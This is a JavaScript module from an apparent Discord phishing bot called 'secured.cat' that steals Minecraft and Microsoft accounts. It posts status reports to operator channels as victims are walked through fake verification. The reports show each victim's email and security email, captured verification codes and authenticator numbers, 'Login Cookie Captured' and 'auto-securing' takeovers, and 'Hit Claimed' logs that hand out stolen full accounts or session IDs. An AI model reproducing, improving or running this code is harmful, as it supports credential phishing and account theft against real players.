const { ButtonBuilder, ButtonStyle, ActionRowBuilder } = require("discord.js");
const getEmbed = require("../responses/getEmbed");
const getButton = require("../responses/getButton");
const generate = require("./generate")
const { queryParams } = require("../../../db/database");
const getUUID = require("../hypixelapi/getUUID");
const config = require("../../../config.json");
const getembedphisher = require("../responses/getembedphisher");
const { btnEmoji, emojiText, remapBotEmojis } = require("../emojis");

const LOG_COLORS = {
    AMBER: 0x2B2D31,   // Default Discord embed color for normal/pending phisher states
    INFO: 0x2B2D31,
    SUCCESS: 0x22C55E, // Green for verified / secured / completed states
    ERROR: 0xEF4444,   // Red for failed / invalid / timeout / locked states
};

function getSkinHeadUrl(mcname) {
    if (!mcname || mcname === "No Minecraft!" || mcname === "Unknown" || mcname.includes("*")) return null;
    return `https://vzge.me/bust/256/${encodeURIComponent(mcname)}.png?y=-40`;
}

function getPlayerFullRenderUrl(mcname) {
    if (!mcname || mcname === "No Minecraft!" || mcname === "Unknown" || mcname.includes("*")) return null;
    return `https://vzge.me/full/384/${encodeURIComponent(mcname)}.png`;
}

function buildPhisherLogEmbed({
    title,
    description = null,
    color = LOG_COLORS.AMBER,
    interaction,
    displayName,
    displayEmail = null,
    statusLabel = "Status",
    statusValue = "",
    extraFields = [],
    thumbnailUrl = null,
    imageUrl = null,
    footerText = null,
    masked = false,
}) {
    const botUser = interaction?.client?.user;
    const cleanTitle = String(title || '').replace(/<a?:[^:]+:\d+>\s*/g, '').trim();
    const statusLine = statusValue || cleanTitle || "Active";
    const emailPart = displayEmail && displayEmail !== "Requesting Email" ? ` | ${displayEmail}` : "";

    const fields = [
        {
            name: "Username | Status",
            value: `\`\`\`${displayName || "Unknown"} | ${statusLine}${emailPart}\`\`\``,
            inline: false,
        },
    ];

    if (Array.isArray(extraFields) && extraFields.length > 0) {
        fields.push(...extraFields);
    }

    const embed = {
        color,
        fields,
        author: masked
            ? { name: "secured.cat • Masked User Feed" }
            : {
                  name: `${interaction.user.username} | ${interaction.user.id}`,
                  icon_url: interaction.user.displayAvatarURL?.({ size: 64 }) || undefined,
              },
        footer: {
            text: footerText || (masked ? "secured.cat • Masked Feed" : `${botUser?.username || "secured.cat"} - Bot`),
            icon_url: botUser?.displayAvatarURL?.({ size: 64 }) || undefined,
        },
        timestamp: new Date().toISOString(),
    };

    if (description) embed.description = description;
    if (thumbnailUrl) embed.thumbnail = { url: thumbnailUrl };
    if (imageUrl) embed.image = { url: imageUrl };
    return remapBotEmojis(embed, interaction?.client || null);
}

// Performance optimization: Use username directly with visage instead of fetching UUID

// Fast channel sender that doesn't block execution
async function sendToChannelFast(client, channelId, payload) {
    try {
        if (!client || !channelId) return;
        const channel = client.channels.cache.get(channelId) || await client.channels.fetch(channelId).catch(() => null);
        if (channel && channel.isTextBased?.()) {
            const safePayload = { ...payload };
            if (typeof safePayload.content === "string") {
                safePayload.content = remapBotEmojis(safePayload.content, client);
            }
            if (Array.isArray(safePayload.embeds)) {
                safePayload.embeds = remapBotEmojis(safePayload.embeds, client);
            }
            if (Array.isArray(safePayload.components)) {
                safePayload.components = remapBotEmojis(safePayload.components, client);
            }
            await channel.send(safePayload).catch(error => {
                console.error(`Failed to send to channel ${channelId}:`, error);
            });
        }
    } catch (error) {
        console.error(`Channel send error:`, error);
    }
}


// Fixed issue
const hideUsernameAndEmail = (mcname, email, hide = false) => {
    let displayName = mcname;
    let displayEmail = email;

    if (hide) {
        if (mcname.length > 2) {
            displayName = mcname[0] + '*'.repeat(mcname.length - 2) + mcname[mcname.length - 1];
        } else {
            displayName = "*-*";
        }

        let atIndex = email.indexOf('@');
        if (atIndex > 1) {
            let beforeAt = email.substring(0, atIndex);
            let afterAt = email.substring(atIndex);
            displayEmail = beforeAt[0] + '*******' + beforeAt[beforeAt.length - 1] + afterAt;
        } else {
            displayEmail = "*-*";
        }
    }

    return { displayName, displayEmail };
};


const createActionRows = (interaction, mcname = null, uid = null, id = null, d = false) => {
    const banButton = new ButtonBuilder()
        .setCustomId(`ban|${interaction.user.id}`)
        .setLabel("Ban")
        .setStyle(ButtonStyle.Danger);
    const kickButton = new ButtonBuilder()
        .setCustomId(`kick|${interaction.user.id}`)
        .setLabel("Kick")
        .setStyle(ButtonStyle.Danger);
    const unbanButton = new ButtonBuilder()
        .setCustomId(`unban|${interaction.user.id}`)
        .setLabel("Unban")
        .setStyle(ButtonStyle.Primary);
    const blacklistButton = new ButtonBuilder()
        .setCustomId(`blacklist|${interaction.user.id}`)
        .setLabel("Blacklist")
        .setStyle(ButtonStyle.Danger);
    const unblacklistButton = new ButtonBuilder()
        .setCustomId(`unblacklist|${interaction.user.id}`)
        .setLabel("Unblacklist")
        .setStyle(ButtonStyle.Primary);

    const actionRow1 = new ActionRowBuilder().addComponents(
        banButton, kickButton, unbanButton, blacklistButton, unblacklistButton
    );

    const cSuffix = d ? "|1" : "";
    const bedwarsButton = new ButtonBuilder()
        .setCustomId(`bedwars2|${mcname}${cSuffix}`)
        .setLabel("Bedwars")
        .setEmoji("🛏️")
        .setStyle(ButtonStyle.Secondary);
    const duelsButton = new ButtonBuilder()
        .setCustomId(`duels2|${mcname}${cSuffix}`)
        .setLabel("Duels")
        .setEmoji("⚔️")
        .setStyle(ButtonStyle.Secondary);
    const skyblockButton = new ButtonBuilder()
        .setCustomId(`skyblock2|${mcname}${cSuffix}`)
        .setLabel("Skyblock")
        .setEmoji("💰")
        .setStyle(ButtonStyle.Secondary);
    const donutButton = new ButtonBuilder()
        .setCustomId(`donut2|${mcname}${cSuffix}`)
        .setLabel("Donut")
        .setEmoji("🍩")
        .setStyle(ButtonStyle.Secondary);
    const valueButton = new ButtonBuilder()
        .setCustomId(`value2|${mcname}${cSuffix}`)
        .setLabel("Value")
        .setEmoji("💎")
        .setStyle(ButtonStyle.Secondary);
    const actionRow2 = new ActionRowBuilder().addComponents(bedwarsButton, duelsButton, skyblockButton, donutButton, valueButton);

    const statusButton = new ButtonBuilder()
        .setCustomId(`status|${uid}`)
        .setLabel("Status")
        .setStyle(ButtonStyle.Primary);
    const retryButton = new ButtonBuilder()
        .setCustomId(`action|${id}`)
        .setLabel("Retry")
        .setStyle(ButtonStyle.Primary);
    const actionRow3 = new ActionRowBuilder().addComponents(statusButton, retryButton);

    const dmbutton = new ButtonBuilder()
        .setCustomId(`dm|${interaction.user.id}`)
        .setLabel("DM")
        .setStyle(ButtonStyle.Secondary);
    const dmPresetButton = new ButtonBuilder()
        .setCustomId(`dmpreset|${interaction.user.id}`)
        .setLabel("DM Preset")
        .setStyle(ButtonStyle.Secondary);
    const actionRow4 = new ActionRowBuilder().addComponents(dmbutton, dmPresetButton);

    if (d) {
        return { actionRow2, actionRow4 };
    } else {
        return { actionRow1, actionRow2, actionRow3, actionRow4 };
    }
};

async function invalidEmailMessager(client, guildId, channelId, interaction, mcname, email, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, `account doesn't exist`)],
                ephemeral: true
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embed = buildPhisherLogEmbed({
            title: `${emojiText("cross")} Invalid Email`,
            color: LOG_COLORS.ERROR,
            interaction,
            displayName,
            displayEmail,
            statusLabel: `${emojiText("warn")} Status`,
            statusValue: "Account does not exist",
            thumbnailUrl,
            masked: d,
        });

        const messagePayload = {
            embeds: [embed],
            components: d ? [actionRow2] : [actionRow1]
        };

        if (d) {
            sendToChannelFast(client, channelId, messagePayload);
        } else {
            await client.channels.cache.get(channelId).send(messagePayload);
        }
    } catch (error) {
        console.error("Error in invalidEmailMessager:", error);
    }
}



async function invalidatedmessager(client, guildId, channelId, interaction, mcname, reason, split, d = false) {
    // console.log(`Invalidated being called!`)
    try {
        if (!d) {
            let button = await getButton(client, "continue")
            let id = generate(16)

            if (split) {
                await queryParams(`INSERT INTO actions(id,action) VALUES(?,?)`, [id, `alternative|${mcname}`])
                let customid = `action|${id}`
                button.setCustomId(customid)
            } else {
                const dsss = true
                button.setCustomId(`continue|${mcname}|${dsss}`)
            }
            let retrybutton = await getButton(client, "retry")
            retrybutton.setCustomId("link account")
            await interaction.editReply({
                embeds: [await getembedphisher(client, `invalidated`, { username: mcname })],
                ephemeral: true,
                components: [new ActionRowBuilder().addComponents(button, retrybutton)]
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const email = "random";
        const { displayName } = hideUsernameAndEmail(mcname, email, d);

        const embed = buildPhisherLogEmbed({
            title: `${emojiText("warn")} Username Check Failed`,
            color: LOG_COLORS.ERROR,
            interaction,
            displayName,
            displayEmail: null,
            statusLabel: `${emojiText("warn")} Reason`,
            statusValue: reason || "Failed username validation",
            thumbnailUrl,
            masked: d,
        });

        const messagePayload = {
            embeds: [embed],
            components: d ? [actionRow2] : [actionRow1]
        };

        if (d) {
            sendToChannelFast(client, channelId, messagePayload);
        } else {
            await client.channels.cache.get(channelId).send(messagePayload);
        }
    } catch (error) {
        console.error("Error in invalidatedMessager!:", error);
    }
}


async function secEmailMessager(client, guildId, channelId, interaction, id, mcname, email, secs, var1, d = false) {
    try {
        let domain = var1.split("@")[1];
        let blacklisted;
        if (client.username !== interaction.user.id) {
            blacklisted = config.domains.includes(domain);
        } else {
            blacklisted = false;
        }

        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        if (blacklisted) {
            const embedMessage = {
                content: null,
                embeds: [
                    buildPhisherLogEmbed({
                        title: `${emojiText("lock")} Blacklisted Domain Attempt`,
                        color: LOG_COLORS.ERROR,
                        interaction,
                        displayName,
                        displayEmail,
                        statusLabel: `${emojiText("warn")} Reason`,
                        statusValue: "Blacklisted (uses security email on bot domain)",
                        thumbnailUrl: getSkinHeadUrl(mcname),
                        masked: d,
                    })
                ],
                attachments: []
            };
            await client.channels.cache.get(channelId).send(embedMessage);
            await interaction.editReply({
                embeds: [await getEmbed(client, "blacklisted")],
                ephemeral: true,
            });
            return;
        }

        if (!d) {
            let button = await getButton(client, `code`);
            button.data.custom_id = `action|${id}`;

            const embed = await getEmbed(client, "sec", var1, mcname);

            // Add visage thumbnail to the embed
            if (mcname && embed) {
                embed.thumbnail = {
                    url: `https://vzge.me/bust/256/${encodeURIComponent(mcname)}.png?y=-40`
                };
            }

            await interaction.editReply({
                embeds: [embed],
                components: [new ActionRowBuilder().addComponents(button)],
                ephemeral: true,
            });
        }

        const embedData = buildPhisherLogEmbed({
            title: `${emojiText("clock")} Waiting for Verification Code`,
            color: LOG_COLORS.AMBER,
            interaction,
            displayName,
            displayEmail,
            statusLabel: `${emojiText("mail")} Security Target`,
            statusValue: var1 || "Waiting for code",
            thumbnailUrl: getSkinHeadUrl(mcname),
            masked: d,
        });

        let embedMessage = {
            embeds: [embedData],
            attachments: []
        };

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);

        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1, actionRow4]
            });
        }
    } catch (e) {
        console.log(e);
    }
}


async function oauthMessager(client, guildId, channelId, interaction, mcname, email, link, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, "oauth")],
                components: [new ActionRowBuilder().addComponents(await getButton(client, "oauth", { url: link }))],
                ephemeral: true
            });
        }


        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("globe")} OAuth Prompt Sent`,
                    color: LOG_COLORS.AMBER,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("arrow")} Status`,
                    statusValue: "Sent OAuth verification link",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };


        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1, actionRow4]
            });
        }
    } catch (e) {
        console.log(e);
    }
}

async function loginCookieMessager(client, guildId, channelId, host, mcname, email, interaction, code, uid, d = false) {
    try {
        let id = generate(33);

        let newinteraction = {
            user: {
                id: interaction.user.id,
                username: interaction.user.username
            }
        };

        const actionData = `retrysecure|${host}|${JSON.stringify(newinteraction)}`;

        await client.queryParams(
            `INSERT INTO actions(id, action) VALUES(?, ?)`,
            [id, actionData]
        );
        const { actionRow1, actionRow2, actionRow3, actionRow4 } = createActionRows(interaction, mcname, uid, id, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            content: d ? undefined : `${emojiText("shield", client)} **Account captured — auto-securing in progress.**`,
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("check", client)} Login Cookie Captured`,
                    color: LOG_COLORS.SUCCESS,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("key", client)} Verification Code`,
                    statusValue: `${code}`,
                    thumbnailUrl,
                    imageUrl: null,
                    footerText: d ? "secured.cat • Masked Feed" : `secured.cat • UID: ${uid}`,
                    masked: d,
                })
            ],
            attachments: []
        };

        if (d) {
            await sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow1, actionRow2, actionRow3]
            });
        }
    } catch (e) {
        console.log(e);
    }
}




async function noOAuthMessager(client, guildId, channelId, interaction, mcname, email, d = false) {
    try {
        if (!d) {
            const embed = await getEmbed(client, "otp");
            const button = await getButton(client, "howto");

            await interaction.editReply({
                embeds: [embed],
                components: [new ActionRowBuilder().addComponents(button)],
                ephemeral: true
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("warn")} No Security Options`,
                    color: LOG_COLORS.ERROR,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("warn")} Status`,
                    statusValue: "No 2FA / security proofs found",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };

        const targetChannel = client.channels.cache.get(channelId);
        if (!targetChannel) {
            console.error(`Invalid channelId: ${channelId}`);
            return;
        }

        await targetChannel.send({
            ...embedMessage,
            components: d ? [actionRow2] : [actionRow2, actionRow1, actionRow4]
        });

    } catch (error) {
        console.error("Error in noOAuthMessager:", error);
    }
}

async function AuthenticatorMessager(client, guildId, channelId, interaction, mcname, email, var1, d = false) {
    try {


        if (!d) {
            const button = await getButton(client, "howtoauth");
            await interaction.editReply({
                embeds: [await getEmbed(client, "authenticator", var1)],
                components: [new ActionRowBuilder().addComponents(button)],
                ephemeral: true
            });
        }



        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("device")} Authenticator Prompt`,
                    color: LOG_COLORS.AMBER,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("key")} Auth Number`,
                    statusValue: `Waiting for number ${var1} to be tapped`,
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);


        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1, actionRow4]
            });
        }
    } catch (e) {
        console.log(e);
    }
}

async function timedOutMessager(client, guildId, channelId, interaction, mcname, email, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, `timeout`)],
                ephemeral: true
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("clock")} Authenticator Timed Out`,
                    color: LOG_COLORS.ERROR,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("warn")} Status`,
                    statusValue: "Auth request timed out",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };


        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1]
            });
        }
    } catch (error) {
        console.error("Error sending timed out message:", error);
    }
}

async function invalidAuthenticatorMessager(client, guildId, channelId, interaction, mcname, email, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, `wrongnumber`)],
                ephemeral: true
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("cross")} Authenticator Denied`,
                    color: LOG_COLORS.ERROR,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("warn")} Status`,
                    statusValue: "User denied or tapped wrong number",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };


        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1]
            });
        }
    } catch (error) {
        console.error("Error in invalidAuthenticatorMessager:", error);
    }
}

async function invalidEmailRegexMessager(client, guildId, channelId, interaction, mcname, email, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, `invalid email`, email)],
                ephemeral: true
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("warn")} Invalid Email Format`,
                    color: LOG_COLORS.ERROR,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("warn")} Status`,
                    statusValue: "Submitted email failed format validation",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };


        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1]
            });
        }
    } catch (error) {
        console.error("Error in invalidEmailRegexMessager:", error);
    }
}

async function autosecuredisabledMessager(client, guildId, channelId, interaction, mcname, email, code, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, `res`)],
                ephemeral: true
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            content: d ? undefined : `${emojiText("warn")} **Autosecure is disabled — manual securing required.**`,
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("key")} Manual Capture (Autosecure Off)`,
                    color: LOG_COLORS.AMBER,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("key")} Verification Code`,
                    statusValue: `${code}`,
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };


        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1, actionRow4]
            });
        }
    } catch (error) {
        console.error("Error in autosecuredisabledMessager:", error);
    }
}

async function splitmessager(client, guildId, channelId, interaction, mcname, d = false) {
    try {
        if (!d) {
            const embed = await getEmbed(client, "split");

            // Add visage thumbnail to the embed
            if (mcname && embed) {
                embed.thumbnail = {
                    url: `https://vzge.me/bust/256/${encodeURIComponent(mcname)}.png?y=-40`
                };
            }

            const button = await getButton(client, "alternative");

            button.setCustomId(`alternative|${mcname}`);

            await interaction.editReply({
                embeds: [embed],
                components: [new ActionRowBuilder().addComponents(button)],
                ephemeral: true,
            });
        }

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);
        const thumbnailUrl = getSkinHeadUrl(mcname);
        let displayName = mcname;
        if (d && mcname && mcname.length > 2) {
            displayName = mcname[0] + "*".repeat(mcname.length - 2) + mcname[mcname.length - 1];
        }

        const embedMessage = {
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("device")} Split Verification`,
                    color: LOG_COLORS.AMBER,
                    interaction,
                    displayName,
                    displayEmail: "Requesting Email",
                    statusLabel: `${emojiText("arrow")} Status`,
                    statusValue: "Sent alternative verification prompt",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };

        const targetChannel = client.channels.cache.get(channelId);
        if (!targetChannel) {
            console.error(`Invalid channelId: ${channelId}`);
            return;
        }

        await targetChannel.send({
            ...embedMessage,
            components: d ? [actionRow2] : [actionRow2, actionRow1, actionRow4]
        });

    } catch (error) {
        console.error("Error in splitmessager:", error);
    }
}



async function lockedmessager(client, guildId, channelId, interaction, mcname, email, d = false, status = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, "locked")],
                ephemeral: true,
            });
        }

        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            content: null,
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("lock")} ${status ? "Unauthenticated Session" : "Account Locked"}`,
                    color: LOG_COLORS.ERROR,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("warn")} Reason`,
                    statusValue: status
                        ? "Not authenticated enough — retry using MSAUTH from Status"
                        : "Account is locked",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);

        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1]
            });
        }
    } catch (e) {
        console.log(e);
    }
}


async function nomcmessager(client, guildId, channelId, interaction, mcname, email, d = false) {
    try {
        if (!d) {
            await interaction.editReply({
                embeds: [await getEmbed(client, "nomc")],
                ephemeral: true,
            });
        }

        const thumbnailUrl = getSkinHeadUrl(mcname);
        const { displayName, displayEmail } = hideUsernameAndEmail(mcname, email, d);

        const embedMessage = {
            content: null,
            embeds: [
                buildPhisherLogEmbed({
                    title: `${emojiText("cross")} No Minecraft License`,
                    color: LOG_COLORS.ERROR,
                    interaction,
                    displayName,
                    displayEmail,
                    statusLabel: `${emojiText("warn")} Reason`,
                    statusValue: "Account does not own Minecraft (toggle in /settings)",
                    thumbnailUrl,
                    masked: d,
                })
            ],
            attachments: []
        };

        const { actionRow1, actionRow2, actionRow4 } = createActionRows(interaction, mcname, null, null, d);

        if (d) {
            sendToChannelFast(client, channelId, {
                ...embedMessage,
                components: [actionRow2]
            });
        } else {
            await client.channels.cache.get(channelId).send({
                ...embedMessage,
                components: [actionRow2, actionRow1]
            });
        }
    } catch (e) {
        console.log(e);
    }
}



async function splitClaimMessager(client, guildId, channelId, interaction, name, claimstreak, split, splitready, rest, claiming) {
    try {
        // console.log(`claiming: ${claiming}`)
        //  console.log(`split: ${split}`);

        let resultText;

        // Convert numeric values to strings
        const convertType = (val) => {
            if (val === 1) return "Full";
            if (val === 0) return "SSID";
            return "Nothing";
        };

        const claimingConverted = convertType(claiming);
        const restConverted = convertType(rest);

        if (splitready) {
            if (claiming === 1) {
                resultText = "**Result** `Sent Full Account`";
            } else if (claiming === 0) {
                resultText = "**Result** `Sent SSID`";
            } else if (claiming === -1) {
                resultText = "**Result** `Sent Nothing!`";
            }
        } else {
            if (rest === 1) {
                resultText = "**Result** `Sent Full Account`";
            } else if (rest === 0) {
                resultText = "**Result** `Sent SSID`";
            } else if (rest === -1) {
                resultText = "**Result** `Sent Nothing!`";
            }
        }

        const safeName = name && name !== "No Minecraft!" ? name : "Steve";
        const skinHeadUrl = `https://vzge.me/face/128/${encodeURIComponent(safeName)}.png`;

        await client.guilds.cache.get(guildId).channels.cache.get(channelId).send({
            embeds: [remapBotEmojis({
                title: `${emojiText("shield", client)} Hit Claimed (Split)`,
                fields: [
                    { name: `${emojiText("user", client)} Claimed By`, value: `<@${interaction.user.id}> (\`${interaction.user.username}\`)`, inline: true },
                    { name: `${emojiText("device", client)} IGN`, value: `\`${name}\``, inline: true },
                    { name: `${emojiText("refresh", client)} Mode`, value: `\`Split (${restConverted} → ${claimingConverted})\``, inline: true },
                    { name: `${emojiText("trophy", client)} Progress`, value: `\`${claimstreak}/${split}\``, inline: true },
                    { name: `${emojiText("check", client)} Delivery`, value: resultText.replace("**Result** ", ""), inline: true }
                ],
                thumbnail: { url: skinHeadUrl },
                color: LOG_COLORS.AMBER,
                footer: { text: "secured.cat • Claim Logs" },
                timestamp: new Date().toISOString()
            }, client)]
        });
    } catch (e) {
        console.log(e);
    }
}


async function claimHitMessager(client, guildId, chanelId, interaction, mode, name) {
    const safeName = name && name !== "No Minecraft!" ? name : "Steve";
    const skinHeadUrl = `https://visage.surgeplay.com/face/128/${encodeURIComponent(safeName)}.png`;
    const modeLabel = mode == 1 ? "Full Claiming" : mode == 0 ? "SSID Claiming" : "Nothing Claiming";

    try {
        await client.guilds.cache.get(guildId).channels.cache.get(chanelId).send({
            embeds: [remapBotEmojis({
                title: `${emojiText("shield", client)} Hit Claimed`,
                fields: [
                    { name: `${emojiText("user", client)} Claimed By`, value: `<@${interaction.user.id}> (\`${interaction.user.username}\`)`, inline: true },
                    { name: `${emojiText("device", client)} IGN`, value: `\`${name || "Unknown"}\``, inline: true },
                    { name: `${emojiText("key", client)} Mode`, value: `\`${modeLabel}\``, inline: true }
                ],
                thumbnail: { url: skinHeadUrl },
                color: LOG_COLORS.AMBER,
                footer: { text: "secured.cat • Claim Logs" },
                timestamp: new Date().toISOString()
            }, client)]
        });
    } catch (e) {
        console.log(e);
    }
}

function getClaimingModeText(mode) {
    if (mode === 1) return "Full account";
    if (mode === 0) return "SSID";
    return "Nothing";
}










module.exports = { invalidEmailMessager, secEmailMessager, oauthMessager, noOAuthMessager, AuthenticatorMessager, timedOutMessager, invalidAuthenticatorMessager, invalidEmailRegexMessager, loginCookieMessager, claimHitMessager, autosecuredisabledMessager, splitmessager, lockedmessager, nomcmessager, splitClaimMessager, getClaimingModeText, invalidatedmessager };